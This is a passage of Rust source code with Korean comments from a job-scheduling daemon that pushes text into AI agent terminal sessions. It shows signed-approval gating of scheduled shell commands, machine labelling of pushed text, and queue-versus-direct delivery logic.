        // 훅을 꺼내 잠금을 푼 뒤 호출한다: 훅 안에서 승인 저장소를 만질 수 있다.
        let hook = TEST_AFTER_FIRST_TTL_READ
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .take();
        if let Some(mut hook) = hook {
            hook();
        }
    }
    let Ok(main1) = read_approval_raw(&main_path) else { return false; };
    let Ok(ttl2) = read_approval_raw(&ttl_path) else { return false; };
    let Ok(main2) = read_approval_raw(&main_path) else { return false; };
    if ttl1 != ttl2 || main1 != main2 {
        return false;
    }
    matches!(approval_raw_has_prefix_trace(ttl1.as_deref(), &toks), Ok(false))
        && matches!(approval_raw_has_prefix_trace(main1.as_deref(), &toks), Ok(false))
}

fn text_command_notes(jobs: &[serde_json::Value]) -> Vec<(String, &'static str)> {
    let builtins = builtin_jobs();
    jobs.iter()
        .filter_map(|job| {
            let id = job.get("id").and_then(|v| v.as_str())?;
            if let Some(builtin) = builtins.iter().find(|b| b["id"].as_str() == Some(id)) {
                let want_marker = builtin.get("_builtin").and_then(|v| v.as_str());
                let is_ours = want_marker.is_some()
                    && job.get("_builtin").and_then(|v| v.as_str()) == want_marker;
                if is_ours
                    && job.get("_builtin_version").and_then(|v| v.as_u64()) == Some(BUILTIN_JOBS_VERSION)
                    && builtin.get("text_command").and_then(|v| v.as_str()).is_some()
                    && job.get("text_command") != builtin.get("text_command")
                {
                    return Some((id.to_string(), "builtin-text-mismatch"));
                }
            }
            job.get("text_command")
                .and_then(|v| v.as_str())
                .filter(|cmd| is_retired_seed_text_command(cmd))
                .map(|_| (id.to_string(), "retired-seed-text"))
        })
        .collect()
}

fn text_command_note_detail(id: &str, kind: &str) -> String {
    match kind {
        "builtin-text-mismatch" => format!(
            "[cysd] schedule: 내장 잡 '{id}' 의 text_command 가 내장 문구와 다르다 — 서명 승인이 없으면 실행이 거부된다(고치지 않는다). 내장 문구로 되돌리려면 그 잡을 지우고 데몬을 다시 띄우라: cys schedule remove {id}"
        ),
        _ => format!(
            "[cysd] schedule: 잡 '{id}' 는 은퇴한 시드 문구다 — 서명 승인이 없으면 실행하지 않는다(오류로 세지 않는다). 지우려면: cys schedule remove {id}"
        ),
    }
}

fn read_schedule_jobs_raw(path: &std::path::Path) -> Option<Vec<serde_json::Value>> {
    let content = std::fs::read_to_string(path).ok()?;
    let root: serde_json::Value = serde_json::from_str(&content).ok()?;
    root.get("jobs")?.as_array().cloned()
}

fn text_command_notes_at(path: &std::path::Path) -> serde_json::Value {
    let jobs = read_schedule_jobs_raw(path).unwrap_or_default();
    serde_json::Value::Object(
        text_command_notes(&jobs)
            .into_iter()
            .map(|(id, kind)| (id, json!(kind)))
            .collect(),
    )
}

/// R-CLI-4: text_command는 데몬이 셸로 실행하므로(schedule.json 편집자 = 임의 셸 실행 벡터) 실행
/// 前 게이트한다. ① 코드 소유 built-in 잡(팩·데몬 저작)의 text_command와 정확 일치 = 신뢰 허용.
/// ② 그 외(사용자·외부 주입·변조된 built-in) = 서명된 승인 레코드(approval.rs) 필요 — 부재 시
/// fail-closed 거부. 서명 시크릿 없이는 레코드 위조 불가라 무게이트 임의 셸 실행을 봉인한다.
/// ③ 은퇴 관문은 fire() 진입부에서 건너뛸지만 정한다 — 실행 권한을 주지 않는다.
fn text_command_allowed(cmd: &str) -> Result<(), String> {
    if is_trusted_builtin_text_command(cmd) {
        return Ok(());
    }
    let Some(secret) = crate::approval::signing_secret() else {
        return Err("text_command 승인 시크릿 부재 — 미승인 셸 실행 거부".into());
    };
    let records = crate::approval::load_records();
    let cwd = std::env::current_dir()
        .ok()
        .map(|p| p.to_string_lossy().to_string());
    if crate::approval::best_match(&records, &secret, cmd, cwd.as_deref(), &[]).is_some() {
        Ok(())
    } else {
        Err(format!(
            "미승인 text_command — built-in 아님·서명 승인 없음(임의 셸 실행 차단): {cmd}"
        ))
    }
}

/// text_command를 셸로 실행해 stdout(trim)을 반환한다 (push 텍스트 산출).
/// 결정론 환원: 진행% 같은 도구 출력을 데몬이 직접 만들어 master 앞에 놓는다.
/// 30초 타임아웃·빈 출력·비정상 종료는 에러 — 잘못된 보고가 무음 전달되지 않는다.
async fn run_text_command(cmd: &str) -> Result<String, String> {
    // R-CLI-4: 무게이트 셸 실행 차단 — built-in 신뢰 또는 서명 승인만 통과.
    text_command_allowed(cmd)?;
    // RC-11: OS별 셸 — Windows는 sh 부재라 heartbeat/report text_command job이 전부 실패했다.
    // fire_command와 동일하게 command_shell()(win=동봉 bash·미탐지 시 cmd) 사용으로 통일.
    let (sh, flag) = command_shell();
    let mut c = tokio::process::Command::new(sh);
    c.arg(flag).arg(cmd).hide_console();
    apply_spawn_env(&mut c); // 동봉 runtime PATH·HOME — 데몬 PATH 로는 python3/printf 미발견
    let fut = c.output();
    let out = match tokio::time::timeout(Duration::from_secs(30), fut).await {
        Ok(Ok(o)) => o,
        Ok(Err(e)) => return Err(format!("text_command spawn 실패: {e}")),
        Err(_) => return Err("text_command 30초 타임아웃".into()),
    };
    if !out.status.success() {
        let err = String::from_utf8_lossy(&out.stderr);
        return Err(format!(
            "text_command 비정상 종료({:?}): {}",
            out.status.code(),
            err.chars().take(200).collect::<String>()
        ));
    }
    // 성공(exit 0)이면 stdout만 push 텍스트로 쓴다. 보고 도구(javis_report)는 진단·실패도
    // stdout 보고문에 담도록 설계됐으므로(예: "cys status 수집 실패"), 성공 경로 stderr는
    // 부차적이라 무시한다 — 비정상 종료(exit≠0)는 위에서 이미 stderr와 함께 에러로 잡힌다.
    let s = String::from_utf8_lossy(&out.stdout).trim().to_string();
    if s.is_empty() {
        return Err("text_command 출력이 비어 있다".into());
    }
    Ok(s)
}

/// ★T-0147-2 층1 **I5 — 인벤토리 예외(명시)**.
///
/// 이 경로(schedule heartbeat inject)는 master stdin 주입자 전수 인벤토리의 I5 항목이고,
/// **W5 범위 밖**이다. 이유: 여기 실리는 잡은 오너가 직접 심은 전자동 사이클 메커니즘이라
/// 라우팅을 자율로 바꾸는 것은 '오너 결정 사항'(설계 §4 유지 리스크·자율 변경 경계)이다.
/// 그래서 **강등하지 않고 계수에서만 명시 제외**한다(M1 예외 예산 — 원장에는 그대로 남는다).
/// 침묵이 아니라 등재된 예외다: 인벤토리에 이름이 있고, 여기 주석이 그 사실을 코드에 못 박는다.
async fn fire_push(daemon: &Arc<Daemon>, job: &Job) -> Result<String, String> {
    let to = job.to.as_deref().ok_or("push job missing 'to'")?;
    // text 결정: text_command가 있으면 데몬이 실행해 stdout을 push 텍스트로 쓴다(결정론 환원).
    // 없으면 정적 text. 둘 다 없으면 에러.
    let text: String = if let Some(cmd) = job.text_command.as_deref() {
        // R2 codex medium: text_command 경로도 같은 셸을 쓰므로 폴백 경고를 동일 배선
        // (command_shell 은 OnceLock 캐시라 재호출 비용 없음).
        #[cfg(windows)]
        {
            let (_s, flag) = command_shell();
            warn_shell_fallback(daemon, flag);
        }
        run_text_command(cmd).await?
    } else {
        job.text
            .as_deref()
            .ok_or("push job missing 'text' or 'text_command'")?
            .to_string()
    };
    // ★R1 심층 방어(원장과 **독립인 2층**): 스케줄 push 는 정의상 기계 유래인데, 라벨 없는 문안
    //   (`--text "다음 액션 착수"`)이 그대로 master stdin 에 꽂히면 in-band 로는 오너 입력과
    //   구별할 수 없었다. 데몬이 발화 시점에 기계 라벨을 **강제 부착**한다 — 클라이언트가
    //   schedule.json 을 손으로 편집해도 우회할 수 없는 자리다(`cys schedule add` 는 파일을
    //   직접 쓰므로 CLI 검증만으로는 부족하다). 이미 라벨이 있는 문안(`[heartbeat] …`·`[wakeup] …`)
    //   은 건드리지 않는다 = 기존 잡 무회귀.
    let text = ensure_machine_label(&text, &job.id);
    let text = text.as_str();

    // fresh 모드: 살아있는 역할이 있어도 무조건 새 surface 기동 → 그 surface에 직접 주입.
    // 역할명은 유일 접미사로 변형 — 원 역할(예: worker)의 살아있는 주소를 탈취하지 않는다.
    // (지침 주입은 role prefix 매칭이라 worker-fresh-*도 WORKER_DIRECTIVE를 받는다)
    if job.fresh {
        let spec = job
            .launch
            .as_ref()
            .ok_or("fresh job requires 'launch' spec")?;
        let mut spec = spec.clone();
        spec.role = format!("{}-fresh-{}", spec.role, now_epoch() as u64);
        let sid = launch_via_cli(daemon, &spec).await?;
        // TTL: fresh surface 누수 차단 — 지정(또는 반복 job 기본) 시간 후 자동 close.
        // 원샷+fresh는 명시 시에만, 반복(time)+fresh는 미설정이어도 기본 TTL로 회수한다.
        // ★(0.14.31 · 리뷰 R1 · codex major) **기동 성공 직후·배달 시도 전**에 건다. 종전에는
        //   `deliver_push(...)?` 뒤였고, 큐 경유가 추가되며 실패 사유(늦은 pause·큐 포화·좌석
        //   소멸)가 늘어났다 — 그 조기 반환은 갓 띄운 좌석을 **회수 약속 없이** 남긴다
        //   (반복 잡이면 매 발화마다 좌석이 단조 누적된다 = 자원 누수).
        // ★(0.14.31 · WP-3 B) fresh 경로에도 같은 배달 선택을 적용한다 — 여기만 직접 주입으로
        //   남기면 `via_queue` 잡이 fresh 옵션 하나로 게이트를 통째 우회한다(같은 계약의 구멍).
        // 갓 띄운 좌석이 곧 대상이다 — 역할 결속은 이 잡의 계약이 아니다.
        //
        // ★(리뷰 R2 · claude minor) 회수 타이머는 **배달을 시도한 뒤** 건다. R1 에서 이 등록을
        //   `deliver_push` 앞으로 옮긴 이유는 "실패로 조기 반환해도 좌석을 회수한다" 였는데,
        //   `effective_close_ttl` 은 `close_after_secs: 0` 을 그대로 Some(0) 으로 돌리므로
        //   멀티스레드 런타임에서 회수가 배달을 **앞지를 수 있었다**(SeatGone·"surface gone").
        //   결과를 손에 쥔 채 등록하면 두 성질을 함께 얻는다: 순서(배달 시도가 먼저)와
        //   무조건성(성공·실패 어느 반환 경로에서도 회수가 걸린다).
        // ★(0.14.52 · S-a C6a) The verdict is the writer's (bounded wait). A refused push diverted to the queue reads
        //   `queued(refused)` and keeps the old reap time, like `queued(modal)` below (resource bound ①).
        let mut handed = None;
        let delivered = match deliver_push_with(daemon, job, sid, text, None, &mut handed) {
            Ok(how) => push_verdict(how, handed).await,
            Err(e) => Err(e),
        };
        if let Some(ttl) = effective_close_ttl(job) {
            let d = Arc::clone(daemon);
            // ★(triage X9) 적재 성공(`"queued"`)은 **배달이 아니다**. 회수는 그 항목의 처분
            //   (배달·만료·폐기)이 정해진 뒤에 한다.
            // ★(0.14.41 · U8 P1) 직접 push 잡이 모달 때문에 우회 적재된 경우(`"queued(modal)"`)는 **종전 회수
            //   시각을 유지**한다 — 처분 대기로 늘리면 관문(모달)에 갇힌 fresh 좌석이 항목 TTL(6h)까지 살아 반복
            //   잡마다 누적될 수 있다(자원 상한 ①). 회수가 먼저 오면 그 항목은 `queue.dropped` 로 정직하게 남는다.
            let await_disposition = matches!(delivered, Ok("queued"));
            let job_id = job.id.clone();
            let timing = ReapTiming::for_job(ttl);
            tokio::spawn(async move {
                reap_fresh_seat(d, sid, job_id, timing, await_disposition).await;
            });
        }
        let how = delivered?;
        return Ok(format!("fresh-launched and {how} (surface:{sid})"));
    }
    let mut sid = daemon.roles.lock().unwrap().get(to).copied();
    // 이 sid 가 **역할 맵에서** 나왔는가(=적재 시점 재검증 대상인가). `if_absent:launch` 로
    // 새로 만든 좌석은 sid 자체가 대상이라 가드를 걸지 않는다.
    let mut from_role_map = sid.is_some();
    // 대상 surface가 죽어 있거나 agent-backed가 아니면(빈 셸) 부재로 간주.
    // agent_meta=None인 surface(new-surface로 만든 빈 zsh 셸)에 자연어 프롬프트를 push하면
    // 셸이 명령으로 해석해 깨진다(예: '[heartbeat]…' → zsh no matches). launch-agent로 등록된
    // 에이전트 pane만 유효 대상 → 빈 셸은 if_absent 규칙으로 처리(owner 보고는 skip).
    if let Some(s) = sid {
        // ★(0.14.31 · 리뷰 R2) 판정은 `alert_route::seat_is_agent_backed` **한 곳**이다.
        //   종전에는 같은 규칙을 여기 인라인으로 복제했고, 경보 라우팅이 그 사본과 갈라져
        //   빈 셸을 목적지로 골랐다. 술어가 하나면 갈라질 수 없다(그 술어는 등록 이력만이
        //   아니라 이미 관측된 부재 증거까지 본다 — Unknown 은 종전대로 통과).
        let valid = daemon
            .get_surface(s)
            .map(|surf| crate::alert_route::seat_is_agent_backed(&surf))
            .unwrap_or(false);
        if !valid {
            sid = None;
            from_role_map = false;
        }
    }

    if sid.is_none() {
        // 값 정규화(trim+소문자) — JSON 직접 편집의 "Skip"·" launch "도 의도대로 처리.
        let if_absent = job
            .if_absent
            .as_deref()
            .map(|s| s.trim().to_ascii_lowercase());
        match if_absent.as_deref() {
            Some("launch") => {
                let spec = job
                    .launch
                    .as_ref()
                    .ok_or("if_absent=launch but no 'launch' spec")?;
                sid = Some(launch_via_cli(daemon, spec).await?);
            }
            // skip: 대상 역할 부재 시 조용히 건너뛴다(Ok) — 에러로 기록하지 않는다.
            // 5분 보고 하트비트처럼 master가 평시 안 떠 있을 수 있는 job이 schedule.error를
            // 매 주기 쌓는 것을 차단한다(보고 '누락'은 무해, '에러 누적'은 모니터링 오염).
            Some("skip") => return Ok(format!("skipped: role '{to}' absent (if_absent=skip)")),
            // 미설정: 의도 불명 — 기존대로 에러로 알린다(설정 누락을 숨기지 않는다).
            _ => return Err(format!("role '{to}' absent (set if_absent=launch|skip)")),
        }
    }
    let sid = sid.ok_or_else(|| format!("role '{to}' absent"))?;
    // ★S1-QUIET (RULING-S1-QUIET-01): a genuine built-in job's line for a head / CEO seat goes through the class table first -
    //   a clean, no-ruling run is written to the lane's seat-line ledger instead of waking the seat.
    if let Some(ledgered) = seat_line_route(daemon, job, sid, text) {
        return Ok(ledgered);
    }
    let guard = from_role_map.then(|| crate::alert_route::RoleGuard::Exact(to));
    let mut handed = None;
    let how = deliver_push_with(daemon, job, sid, text, guard, &mut handed)?;
    let how = push_verdict(how, handed).await?;
    Ok(format!("{how} to {to} (surface:{sid})"))
}

/// ★(0.14.31 · WP-3 B) 대상 좌석이 확정된 **뒤** 배달 방식을 고른다 — 큐 경유 또는 직접 주입.
///
/// 대상 선택(`fresh`·`if_absent`·빈 셸 판정)은 **위에서 이미 끝났다**: 그 앞에 끼워 넣으면
/// 기존 잡들의 대상 의미가 조용히 바뀐다. 반대로 마지막 `inject` 한 곳만 바꾸면 `fresh` 경로가
/// 게이트를 계속 우회한다 — 그래서 두 주입 지점이 **같은 이 함수**를 부른다.
///
/// 큐 경유는 배달 원장을 여기서 쓰지 않는다: 큐 배달 경로가 선기록(origin `queue`)과 영수증을
/// 자기 시점에 남긴다(여기서 `record_audited` 를 또 하면 한 발화가 원장에 두 번 남는다).
/// 큐 포화·좌석 소멸은 **에러**다 — 성공으로 보고하면 발화가 사라진 사실이 묻힌다.
///
/// 【`role_guard`】 대상 sid 를 **역할 맵에서 골랐다면** 적재 시점에 그 결속이 아직 유효한지
/// 다시 본다(리뷰 R1 · codex 추가지적). 역할 조회와 적재가 다른 트랜잭션이라, 그 사이에
/// `claim_role` 인계가 끝나면 정기 점검이 **버려진 셸**로 들어간다. 갓 띄운 좌석(`fresh`·
/// `if_absent:launch`)은 sid 자체가 대상이므로 가드를 걸지 않는다(걸면 launch 직후의
/// 등록 지연이 곧 실패가 된다).
/// Specimens' entry: the push without the fire task's verdict wait (the test-only synchronous settle still applies).
#[cfg(test)]
fn deliver_push(
    daemon: &Arc<Daemon>,
    job: &Job,
    sid: u64,
    text: &str,
    role_guard: Option<crate::alert_route::RoleGuard<'_>>,
) -> Result<&'static str, String> {
    deliver_push_with(daemon, job, sid, text, role_guard, &mut None)
}

/// `handed` receives the push's request when it went to the writer (`"pushed"`), for [`push_verdict`].
fn deliver_push_with(
    daemon: &Arc<Daemon>,
    job: &Job,
    sid: u64,
    text: &str,
    role_guard: Option<crate::alert_route::RoleGuard<'_>>,
    handed: &mut Option<PushHandle>,
) -> Result<&'static str, String> {
    if !job.uses_queue() {
        // ★(0.14.31 · 리뷰 R2 · claude minor) 직접 주입 분기도 **같은 역할 가드**를 받는다.
        //   종전에는 큐 경유 분기에만 가드가 있었고, 그래서 기존 builtin push(하트비트 등)는
        //   선택과 주입 사이의 인계 경쟁이 그대로였다 — 인계가 끝난 뒤 구 좌석에 주입하면
        //   그 문안은 버려진 셸에 타이핑된다.
        //   좌석 조회와 역할 재검증을 **한 임계영역**에서 하고(락 순서 surfaces → roles =
        //   `close_surface`·`claim_role` 과 동순), 그렇게 확정한 `Arc<Surface>` 로 주입한다.
        //   ★정직한 한계: PTY 쓰기까지 락을 쥘 수는 없으므로(원장 I/O·writer 채널) 검증
        //   **직후**의 인계는 여전히 지나간다. 큐 경유 경로도 삽입 이후에는 같은 성질이다.
        let surface = resolve_push_target(daemon, sid, role_guard)?;
        // ★(0.14.42 · 설계 H2 · U8 P1 확장) 주입 직전 **양성 관측된 하드축**만 본다(공용 판정 H0).
        //   · pause(틱 확인과 push 사이의 늦은 kill-switch · ⓒ) → Err(delivery_frozen) — 주입도 적재도 없다.
        //   · 모달(종전 U8 P1)·quiescing(사이클 창)·사람 입력 30s·화면 초안 → 좌석 큐로 **우회**한다. 큐 게이트가
        //     같은 술어로 그 축이 풀린 뒤 배달한다(quiescing 창은 H1 이 붙잡는다). 1발화 = 큐 1항목 · 같은 잡
        //     발신은 병합 · 보호선 [`SCHEDULE_FALLBACK_HEADROOM`](50) · 주기 잡 TTL ≤ 주기(대기 1회분).
        //   · 관측 불능(마커 미정의·커서행 미관측·alt 파손·계수 단독)과 판정 패닉은 **종전 직접 주입**이다 — UI 가
        //     깨져도 하트비트·wakeup·자기 예약 wake 의 생명선이 끊기지 않는다(③). 시간 면제(ceiling)는 없다(§8-3).
        //   · busy(작업 중)는 막지 않는다(잔여) — §8 안에서 막는 유일한 방법이 큐 보류이고 그것이 ③ 을 만든다.
        //   · 셸 단독 축은 넣지 않는다(대상 선택의 `seat_is_agent_backed` 가 이미 본다).
        //   · ★(리뷰 F1 · RR1-F1-XSOCK · ③) 기계 소유로 입증된 초안(CLI 기계 send 의 Return 누락 잔여 — 검증 좌석 · 교차 소켓
        //     자기신고 · 익명 command 잡 · 데몬 자신의 붙여넣기)은 초안 축이
        //     아니다(H0 `draft_machine_owned`) — 종전(pre-H)처럼 직접 주입해 잔여를 병합 제출한다. 큐는 입력줄 점유를
        //     스스로 비우지 않아, 우회하면 푸는 주체 없이 heartbeat·wakeup 이 무기한 침묵한다.
        //   · fresh 잡은 pause 재확인과 기존 모달만 본다(새 축 없음 · 회수 타이머 의미 무변경).
        //   노브(`CYS_MACHINE_INJECT_HOLD` 에서 schedule 제외)면 종전 U8 P1 과 byte-identical 이다(상한 100 · TTL 없음).
        // ★(0.14.56 · P1 D9 §5-7 · D3-BOUND r2 §1.2) the claim guard and its baseline S0, BEFORE the judgment; handed to
        //   `inject_on` (its one production caller is below).
        let d9 = crate::governance::D9WriterGuard::for_target(daemon, &surface);
        if crate::governance::machine_hold_enabled(crate::governance::MachineInjector::Schedule) {
            use crate::governance::MachineHold as H;
            let hold = crate::governance::machine_direct_hold(daemon, &surface, schedule_hold_axes(job.fresh));
            // ★(R3SH-1 · R3SH-2) 초안 우회 추적 — 초안이 아닌 판정은 이 잡의 연속 기록을 끊는다.
            let draft_step = match hold {
                Some(H::Draft) => Some(draft_divert_step(daemon, &surface, job)),
                _ => {
                    draft_divert_reset(daemon, sid, &job.id);
                    None
                }
            };
            match hold {
                Some(H::Paused) => return Err(SCHEDULE_FROZEN_ERR.to_string()),
                // ★(R3SH-1) 입증 못 한 기계 모양 초안 위에서 연속 우회 상한을 넘겼다 — 종전(pre-H) 직접 주입(유계 폴백).
                Some(H::Draft) if draft_step == Some(DraftStep::Fallback) => {}
                Some(h @ (H::Modal | H::Quiescing | H::Authoritative | H::HumanActive | H::Draft)) => {
                    // ★(0.14.56 · PKG1-M1 · head check condition 3) no wildcard arm: a new MachineHold variant must be routed here
                    //   on purpose (the arm that existed until 77f66491 was `_ => "queued(gate:draft)"`).
                    let label = match h {
                        H::Modal => "queued(modal)",
                        H::Quiescing => "queued(gate:quiescing)",
                        H::Authoritative => "queued(gate:authoritative)",
                        H::HumanActive => "queued(gate:human)",
                        H::Draft => "queued(gate:draft)",
                        H::Paused | H::ShellOnly | H::ProbeFailed => unreachable!("bound by the arm pattern above"),
                    };
                    let enqueued = enqueue_schedule_divert(
                        daemon,
                        job,
                        sid,
                        text,
                        role_guard,
                        SCHEDULE_FALLBACK_HEADROOM,
                        schedule_divert_ttl_secs(job),
                    )?;
                    if h == H::Draft {
                        draft_divert_note_starved(daemon, &surface, job);
                    }
                    return Ok(if enqueued { label } else { "queued(dedup)" });
                }
                Some(H::ShellOnly | H::ProbeFailed) | None => {}
            }
        } else if crate::governance::seat_modal_foreground(&surface) {
            // ★(0.14.41 · U8 P1 · 노브로 복원한 종전 경로) 모달 전경이면 좌석 큐로 우회(상한 100 · 데몬 기본 TTL).
            return enqueue_schedule_push(daemon, job, sid, text, role_guard, SCHEDULE_QUEUE_CAP, None)
                .map(|_| "queued(modal)");
        }
        // ★(0.14.52 · S-a C6a) One checked agent request; its settlement counts the submitted line (0.14.43 C8 rule) or keeps a
        //   refused push in the seat queue (보류·전환 판정은 위 H0 가 이미 끝냈다 · 이 계상은 어떤 게이트도 바꾸지 않는다).
        let origin = PushOrigin {
            job: job.clone(),
            role: role_guard.map(|g| match g {
                crate::alert_route::RoleGuard::Exact(r) => (r.to_string(), false),
                crate::alert_route::RoleGuard::Prefix(p) => (p.to_string(), true),
            }),
        };
        *handed = Some(inject_on(daemon, &surface, text, Some(origin), d9)?);
        return Ok("pushed");
    }
    enqueue_schedule_push(daemon, job, sid, text, role_guard, SCHEDULE_QUEUE_CAP, None).map(|_| "queued")
}

/// ★(0.14.42 · 설계 H2) 스케줄 직접 push 가 보는 하드축. 사람 입력 창은 큐 배달 게이트와 같은 값
/// (`CYS_QUEUE_HUMAN_QUIET_SECS` · 기본 30s). fresh 잡은 pause·모달만(갓 띄운 좌석 · 새 축 없음).
fn schedule_hold_axes(fresh: bool) -> crate::governance::MachineHoldAxes {
    use crate::governance::MachineHoldAxes;
    // ★(0.14.56 · PKG1-M1 · design sec 3.5 W-8) `authoritative` for fresh and non-fresh jobs alike: a push into a seat whose
    //   queue holds the cycle's converted [RESUME] is diverted into that queue, FIFO behind the job.
    if fresh {
        return MachineHoldAxes { pause: true, authoritative: true, modal: true, ..MachineHoldAxes::NONE };
    }
    MachineHoldAxes {
        pause: true,
        quiescing: true,
        authoritative: true,
        human: true,
        modal: true,
        draft: true,
        human_window_secs: crate::governance::queue_human_quiet_secs(),
        ..MachineHoldAxes::NONE
    }
}

/// ★(0.14.42 · 설계 H2) 하드축 우회 항목의 TTL — 주기 잡은 `min(주기, 데몬 기본)` 이라 대기가 1회분으로 묶인다
/// (다음 회차가 새 문안으로 다시 적재하고, 만료분은 만료 큐로 간다). 원샷(at)·일일(time) 잡은 `None`(데몬 기본 6h).
/// 운영자가 데몬 TTL 을 껐으면(0) 그 선택을 따른다(`None` = 상속). 주기 0(비활성 잡의 run-now)은 원샷과 같다.
fn schedule_divert_ttl_secs(job: &Job) -> Option<u64> {
    // ★(0.14.42 · R3SH-5 ①) 자기 예약 원샷 wake(`at`)는 발화 시점에 파일에서 지워져 **다시 오지 않는다** — 우회 항목이
    //   데몬 기본 TTL(6h)로 만료되면 그 wake 는 조용히 사라진다(오너 밤샘 부재 = 초안 보류 6h 초과). 만료 없음(0)으로
    //   두고 초안이 풀리면 배달한다. 같은 잡의 대기는 1회분이라(R1-F3 적재 중복 제거) 쌓이지 않는다.
    //   fresh 원샷은 제외한다 — 회수 타이머가 미처분 항목을 기다리므로 만료 없는 항목이면 갓 띄운 좌석이 영영 회수되지 않는다.
    if job.at.is_some() && !job.fresh && job.every_minutes.filter(|m| *m > 0).is_none() {
        return Some(0);
    }
    let period = job.every_minutes.filter(|m| *m > 0)?.saturating_mul(60);
    let base = crate::state::queue_ttl_default_secs();
    (base > 0).then(|| period.min(base))
}

/// ★(0.14.42 · R1-F3) 하드축 우회 적재 — **같은 잡의 미배달 항목이 이미 이 좌석 큐에 있으면 새로 싣지 않는다**
/// (`Ok(false)`). 반환 `Ok(true)` = 적재함.
///
/// 【왜】 주기 잡 TTL 을 주기로 묶어도(대기 1회분) 다음 회차 발화가 만료 패스보다 먼저 오면 같은 잡의 옛 항목과 새 항목이
/// 함께 산다(적재 시점 중복 제거 없음). 한 좌석을 겨누는 주기 잡이 26개를 넘으면 전체 깊이 보호선 50 을 넘겨 회차마다
/// `schedule.error(queue_full)`·`queue.depth_high` 가 났다(S1 실측). 같은 잡 발신의 병합은 배달 때 다이제스트로만 일어났다.
/// 옛 항목을 남기는 이유: 치환(삭제 + 새 적재)은 인계 예약·묘비·원장 규약을 모두 다시 지나야 하는 새 삭제 경로다 — 남는
/// 항목은 제 TTL(≤ 주기)로 만료되고 다음 회차가 새 문안으로 다시 싣는다(최대 1주기 낡음 · 유실 0).
fn enqueue_schedule_divert(
    daemon: &Arc<Daemon>,
    job: &Job,
    sid: u64,
    text: &str,
    role_guard: Option<crate::alert_route::RoleGuard<'_>>,
    cap: usize,
    ttl_secs: Option<u64>,
) -> Result<bool, String> {
    let from = format!("{SCHEDULE_QUEUE_ORIGIN}:{}", job.id);
    if let Some(s) = daemon.get_surface(sid) {
        let q = s.pending_queue.lock().unwrap_or_else(|e| e.into_inner());
        if q.iter().any(|e| e.from.as_deref() == Some(from.as_str())) {
            return Ok(false);
        }
    }
    enqueue_schedule_push(daemon, job, sid, text, role_guard, cap, ttl_secs).map(|_| true)
}

/// ★(R3SH-1) 초안 우회 추적의 판정.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DraftStep {
    /// 초안을 지킨다(큐 우회).
    Divert,
    /// 연속 우회 상한을 넘긴 기계 모양 초안 — 직접 주입(pre-H).
    Fallback,
}

/// (데몬 소켓, 좌석, 잡) → 연속 초안 우회 기록. 휘발(재기동 = 새로 센다 = 보수 방향).
#[derive(Debug, Clone)]
struct DraftDivert {
    /// 기록을 시작한 입력 세대 — 입력줄이 변하면(제출·사람 키·주입) 새 기록이다.
    gen: u64,
    count: u32,
    since: std::time::Instant,
    fallback_noted: bool,
    starved_noted: bool,
}

type DraftDivertKey = (std::path::PathBuf, u64, String);

fn draft_diverts() -> &'static std::sync::Mutex<HashMap<DraftDivertKey, DraftDivert>> {
    static M: std::sync::OnceLock<std::sync::Mutex<HashMap<DraftDivertKey, DraftDivert>>> = std::sync::OnceLock::new();
    M.get_or_init(Default::default)
}

fn draft_divert_reset(daemon: &Arc<Daemon>, sid: u64, job_id: &str) {
    let mut m = draft_diverts().lock().unwrap_or_else(|e| e.into_inner());
    m.remove(&(daemon.socket_path.clone(), sid, job_id.to_string()));
}

/// ★(R3SH-1) 초안 판정 1회를 기록하고 이번 회차의 처리를 고른다.
///
/// 폴백 조건(전부): 주기 잡 ∧ 사람 바이트 0(GUI 로 친 오너 글자가 아님) ∧ 같은 입력 세대 ∧ 기록 시작 뒤 사람 입력 없음 ∧
/// 연속 [`SCHEDULE_DRAFT_DIVERT_MAX`] 회 초과. 원샷은 폴백하지 않는다(만료 없는 우회 항목으로 기다린다 — R3SH-5).
/// 실패 방향: 입력줄이 변하거나 사람이 손대면 기록이 새로 시작된다(보류 쪽) · 폴백은 pre-H 동작(병합 제출)이지 새 거동이 아니다.
fn draft_divert_step(daemon: &Arc<Daemon>, surface: &Arc<crate::state::Surface>, job: &Job) -> DraftStep {
    let gen = surface.input_gen.load(std::sync::atomic::Ordering::Acquire);
    let human_bytes = surface.pending_view().human_raw; // Ghost g3: settled + in flight (head ruling D1)
    let last_human = *surface.last_human_input.lock().unwrap_or_else(|e| e.into_inner());
    let periodic = job.every_minutes.is_some_and(|m| m > 0);
    let key = (daemon.socket_path.clone(), surface.id, job.id.clone());
    let (count, first_fallback) = {
        let mut m = draft_diverts().lock().unwrap_or_else(|e| e.into_inner());
        let now = std::time::Instant::now();
        let rec = m.entry(key).or_insert(DraftDivert {
            gen,
            count: 0,
            since: now,
            fallback_noted: false,
            starved_noted: false,
        });
        let touched = last_human.is_some_and(|t| t > rec.since);
        if rec.gen != gen || touched {
            *rec = DraftDivert { gen, count: 0, since: now, fallback_noted: false, starved_noted: false };
        }
        rec.count = rec.count.saturating_add(1);
        let fallback = periodic && human_bytes == 0 && rec.count > SCHEDULE_DRAFT_DIVERT_MAX;
        let first = fallback && !rec.fallback_noted;
        if fallback {
            rec.fallback_noted = true;
        }
        (if fallback { Some(rec.count) } else { None }, first)
    };
    let Some(n) = count else {
        return DraftStep::Divert;
    };
    if first_fallback {
        daemon.bus.publish(
            "schedule.draft_fallback",
            "schedule",
            Some(surface.id),
            json!({"job_id": job.id, "surface_id": surface.id, "consecutive_diverts": n - 1,
                   "note": "입력줄의 초안이 사람 입력 없이 같은 채로 연속 우회 상한을 넘겼다(사람 바이트 0 — 기계 잔여로 추정) — \
                            종전(pre-H)처럼 직접 주입해 병합 제출한다(heartbeat·wakeup 무기한 침묵 차단)"}),
        );
    }
    DraftStep::Fallback
}

/// ★(0.14.42 · R3SH-2 (c)) 초안 우회가 기아 임계(`CYS_QUEUE_STARVE_ALERT_SECS` · 기본 600s) 이상 이어지면 `queue.starved` 를
/// 보류 에피소드(같은 입력 세대)마다 1회 낸다. 우회 항목은 TTL ≤ 주기(5분)로 만료·재적재되므로 머리 나이 기준의 틱 경보가
/// 영영 나지 않았다 — 오너가 초안을 남기고 자리를 비운 동안 주기 신호 전체가 멈춘 사실이 보이지 않았다. 발행뿐(자동 조치 없음).
fn draft_divert_note_starved(daemon: &Arc<Daemon>, surface: &Arc<crate::state::Surface>, job: &Job) {
    let threshold = crate::governance::queue_starve_alert_secs();
    if threshold == 0 {
        return;
    }
    let waited = {
